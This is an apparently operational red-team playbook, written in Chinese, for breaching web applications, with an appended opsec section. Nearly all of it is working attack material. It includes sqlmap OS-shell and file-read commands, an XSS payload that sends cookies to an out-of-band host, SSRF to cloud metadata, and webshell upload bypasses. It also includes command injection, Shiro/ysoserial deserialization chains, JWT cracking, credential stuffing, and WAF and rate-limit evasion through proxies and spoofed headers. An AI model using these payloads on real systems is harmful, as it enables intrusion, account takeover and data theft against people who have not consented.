# 02 Web 打点

顺序：先指纹定 CMS/框架 → 再找已知 CVE → 再手工点参数 → 最后扫描器兜底。
每条结论先给「复现请求」，再给「利用」。

## 1. SQL 注入

```sh
# 自动化（先 level/risk 保守）
sqlmap -u "http://{{TARGET}}/path?{{PARAM}}=1" --batch --level 3 --risk 2 --random-agent --tamper=space2comment
# 有 cookie / POST
sqlmap -u "http://{{TARGET}}/login" --data "user=a&pass=b" --cookie "PHPSESSID={{SID}}" --batch
# 注入点判定：布尔差
curl -s "http://{{TARGET}}/p?id=1 and 1=1" | wc -c
curl -s "http://{{TARGET}}/p?id=1 and 1=2" | wc -c   # 长度不同即疑似
```
判据：sqlmap `[INFO] the back-end DBMS is MySQL` 且 `Parameter: id (GET)` → 已定。
失败判别：`all tested parameters do not appear to be injectable` → 试 `--tamper=space2hash`、改 `--dbms`；WAF 429 → `--delay 2 --random-agent`。

提权链（SQLi → RCE）：
```sh
sqlmap -u "..." --os-shell --batch          # MySQL/PG 有 FILE 权限时
sqlmap -u "..." --file-read=/etc/passwd --batch
sqlmap -u "..." --sql-shell
```

## 2. XSS

```html
<script>alert(1)</script>
<img src=x onerror=fetch('http://{{OAST}}/?c='+document.cookie)>
<svg onload=alert(1)>
"><svg/onload=alert(1)>
```
盲打 payload 用 `{{OAST}}`（interactsh / webhook.site）：
```sh
interactsh-client -v
```
判据：OAST 回显带 cookie 或 ua。
失败判别：`<` 被过滤 → 用事件属性不带括号（`onerror=alert`1``）或 HTML 实体编码 `&#x3c;`。

## 3. SSRF

```sh
# 本地回环 / 内网
url=http://127.0.0.1:6379
url=http://169.254.169.254/latest/meta-data/
url=file:///etc/passwd
url=gopher://127.0.0.1:6379/_INFO
# 外带确认
url=http://{{OAST}}/
```
判据：返回内容含 `root:` 或 OAST 收到请求。
失败判别：只允许 http 协议 → 换 `http://127.0.0.1:80@{{OAST}}/`；DNS 不通 → 换 IP 带 port。

## 4. 文件上传

```sh
# 双扩展名 + 改 Content-Type
curl -F "file=@shell.php;filename=shell.php.jpg;type=image/jpeg" http://{{TARGET}}/upload
# .htaccess（Apache）
printf 'AddType application/x-httpd-php .jpg\n' > .htaccess
# 图片马
cat shell.php >> avatar.jpg
# 解析确认
curl -s http://{{TARGET}}/uploads/shell.php.jpg
```
判据：响应返回路径且访问时输出命令结果。
失败判别：`extension not allowed` → 试 `.php5/.phtml/.pht/.phar`；后端大小写过滤 → `.PhP`；`Content-Type` 校验 → 用合法图片加 `\x00` 截断或二次渲染绕过。

## 5. 命令注入 / RCE

```sh
;id
|id
$(id)
`id`
%0aid
&&id
;curl http://{{OAST}}/$(id)
# 时间盲
;ping -c 3 127.0.0.1
;sleep 3
```
判据：响应回显 `uid=` 或 OAST 收到 DNS。
失败判别：黑名单拦 `;` → 换 `\n`、`%0a`、`${IFS}`、`$()`。

## 6. 反序列化（按框架选）

```sh
# Shiro：看 cookie 是否 rememberMe=deleteMe
curl -I http://{{TARGET}}/ | grep -i set-cookie
# 用 shiro-550 工具（rememberMe 硬编码密钥）
java -jar shiro_attack.jar -t http://{{TARGET}} -k "kPH+bIxk5D2deZiIxcaaaA=="
# Fastjson：发 JSON 看是否解析
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}}
# 常用链
java -jar ysoserial.jar CommonsBeanutils1 "id" > payload.ser
curl --data-binary @payload.ser http://{{TARGET}}/api
# PHP
phpggc Laravel/RCE1 system id
```
判据：响应时间差 / OAST 回连 / 返回 `id` 输出。
失败判别：`class not found` → 换依赖链；被 WAF 拦 → base64 或 hex 包一层放在 header。

## 7. 越权 / IDOR

```sh
# 横向：换 cookie / token
curl -H "Authorization: Bearer {{TOKEN_B}}" http://{{TARGET}}/api/user/{{ID_A}}
# 纵向：普通用户打管理接口
curl -H "Cookie: {{LOW_PRIV_COOKIE}}" http://{{TARGET}}/admin/api/users
# 遍历
for i in $(seq 1 100); do curl -s -o /dev/null -w "%{http_code}\n" http://{{TARGET}}/api/order/$i; done | sort | uniq -c
```
判据：`200` 返回不属于当前身份的数据。
失败判别：返回 403 但 body 带数据 → 已越权；全 401 → 换 header 名（`X-Forwarded-User`、`X-Original-URL`）。

## 8. 认证绕过 / JWT

```sh
# JWT 解码
cut -d. -f1,2 <<< "$JWT" | tr '.' '\n' | while read s; do echo $s | base64 -d 2>/dev/null; echo; done
# 改 alg=none
# 弱密钥爆破
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# 签名伪造
python3 jwt_tool.py $JWT -T
```
判据：改 payload 后接口仍 200 → 已绕过。
失败判别：签名校验严格 → 试 `kid` 路径穿越、`jku` 指向自建 JWKS、`alg=none` + 空签名。

## 9. 验证码 / 爆破 / 撞库

```sh
# 重放：验证码与 session 解绑
# 撞库
ffuf -u http://{{TARGET}}/login -X POST -H "Content-Type: application/json" -d '{"u":"FUZZ","p":"{{PASS}}"}' -w users.txt -mc 302
# 限速规避
--rate 5 -p 2   # 每 2 秒 5 个
```
判据：302 带 `Set-Cookie: session=` → 登录成功。
失败判别：全 429 → 换 IP、加 XFF、降速；验证码阻断 → 检查是否可空/可复用/可 OCR。

## 10. WAF 识别与绕过

```sh
wafw00f http://{{TARGET}}
nmap --script http-waf-detect -p 80,443 {{TARGET}}
```
| WAF | 绕过 |
|---|---|
| 云 WAF | 大小写、双写、内联注释 `/*!50000select*/`、URL 双编码 |
| ModSecurity | 加 `--tamper=modsecurityversioned` |
| 自定义规则 | 分块传输、参数污染（`?id=1&id=2`）、`X-Original-URL` |
| IP 封禁 | `X-Forwarded-For: 127.0.0.1`、`X-Real-IP`、换出口 |

判据：同一 payload 返回非 403 且内容变化。
失败判别：全 403 → 换编码链（`%25%32%35`），或降速隔 60s 再试。

## 11. 快速清单（一页过）

- [ ] 指纹、版本、CMS、CVE 编号
- [ ] 参数是否有 SQLi / 命令注入 / SSTI / XXE
- [ ] 响应头有无内网 IP、调试栈、版本
- [ ] 上传点、下载点（任意文件读）、导出点
- [ ] 登录点：弱口令、验证码、默认账号
- [ ] 接口：未授权、越权、批量遍历
- [ ] 前端 JS：硬编码 key、内网域名
- [ ] 已打点后写 `shots/` 存证据（请求 + 响应）


---

## 附：并入自 rt-opsec


#### 1. 侦察链（一次贴完，在 B 上）

```sh
T={{TARGET}}; O=/tmp/out; mkdir -p $O
subfinder -d $T -all -silent -o $O/subs.txt \
  && httpx -l $O/subs.txt -sc -title -tech-detect -mc all -o $O/alive.txt
nmap -sT -Pn -sV --version-light -p- --min-rate 500 $T -oN $O/ports.txt
whatweb -a 3 http://$T | tee $O/fp.txt
gau $T --threads 5 | sort -u > $O/urls.txt
ffuf -u http://$T/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -t 20 -rate 50 -mc 200,204,301,302,403 -o $O/ffuf.json
```
期望：`alive.txt` 有 200/403 行带标题；`ports.txt` 有 open；`ffuf.json` 有命中。
失败判别：
- `subfinder: command not found` → CT 兜底：`curl -s "https://crt.sh/?q=%25.$T&output=json" | jq -r '.[].name_value' | sort -u`
- 全 429 → 降 `-rate 20`，加 `-H 'X-Forwarded-For: {{RAND}}'`
- 端口全 filtered → 换 `-p 80,443,8080,8443,3389,22`

#### 2. 敏感路径快查

```sh
for p in .git/HEAD .env config.php.bak swagger-ui.html actuator/env phpinfo.php .DS_Store WEB-INF/web.xml; do
  echo "$(curl -sk -o /dev/null -w '%{http_code}' http://$T/$p) $p"; done
```
判据：`.git/HEAD` 200 且含 `ref: refs/heads/` → `git-dumper` 拉源码。

#### 3. JS 接口提取

```sh
grep -Ei '\.js(\?|$)' $O/urls.txt | sort -u > $O/js.txt
grep -oE '(/api/[A-Za-z0-9_/-]+|/v[0-9]+/[A-Za-z0-9_/-]+)' $O/js.txt | sort -u
grep -Eo '(AKIA[0-9A-Z]{16}|sk-[A-Za-z0-9]{20,}|Bearer [A-Za-z0-9._-]+)' $O/js.txt
```

#### 5. XSS / SSRF

```html
<img src=x onerror=fetch('http://{{OAST}}/?c='+document.cookie)>
<svg onload=alert(1)>
```
```sh
url=http://127.0.0.1:6379
url=http://169.254.169.254/latest/meta-data/
url=file:///etc/passwd
url=http://{{OAST}}/
```
判据：OAST 回显 / 响应含 `root:`。
失败判别：只允许 http → `http://127.0.0.1:80@{{OAST}}/`。

#### 6. 文件上传 / 命令注入

```sh
curl -F "file=@shell.php;filename=shell.php.jpg;type=image/jpeg" http://$T/upload
printf 'AddType application/x-httpd-php .jpg\n' > .htaccess
cat shell.php >> avatar.jpg

#### 7. 反序列化 / 越权 / JWT

```sh
curl -I http://$T/ | grep -i set-cookie                # Shiro: rememberMe=deleteMe
java -jar ysoserial.jar CommonsBeanutils1 "id" > p.ser
curl --data-binary @p.ser http://$T/api
curl -H "Authorization: Bearer {{TOKEN_B}}" http://$T/api/user/{{ID_A}}    # IDOR
for i in $(seq 1 100); do curl -s -o /dev/null -w "%{http_code}\n" http://$T/api/order/$i; done | sort | uniq -c
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
python3 jwt_tool.py $JWT -T
```
判据：回显命令结果 / 200 返回他人数据 / `Status: Cracked`。

#### 8. WAF 与规避

```sh
wafw00f http://$T
```
| WAF | 绕过 |
|---|---|
| 云 WAF | 大小写、双写、内联注释 `/*!50000select*/`、URL 双编码 |
| ModSecurity | `--tamper=modsecurityversioned` |
| 自定义 | 参数污染 `?id=1&id=2`、`X-Original-URL` |
| IP 封禁 | `X-Forwarded-For: 127.0.0.1`、换出口（B 上换代理） |

#### 9. 节奏（配合 10 卷）

侦察阶段 `-rate 50`、单线程优先；遇到 429 或 403 立刻降到 `-rate 10`。被封可换 B 或走住宅代理。

#### 10. 产出清单

| 文件 | 必含 |
|---|---|
| `subs.txt` | 去重子域 |
| `alive.txt` | URL / 状态码 / 标题 / 技术栈 |
| `ports.txt` | 端口 / 服务 / 版本 |
| `urls.txt` | 带参 URL |
| `ffuf.json` | 路径 / 状态码 / 长度 |

缺字段 → 补跑，不拿「差不多」交差。
